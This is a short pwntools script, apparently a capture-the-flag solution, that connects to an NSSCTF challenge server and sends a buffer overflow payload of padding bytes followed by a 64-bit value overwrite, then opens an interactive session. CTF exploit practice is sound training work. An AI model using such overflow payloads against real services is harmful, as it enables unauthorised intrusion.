from pwn import *
import hashlib

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node7.anna.nssctf.cn', '28593')
# c = hex(str(11.28121)).decode()
# print(c)
payload = flat(b'A' * (0x30 - 0x4), p64(0x41348000))

p.sendline(payload)
p.interactive()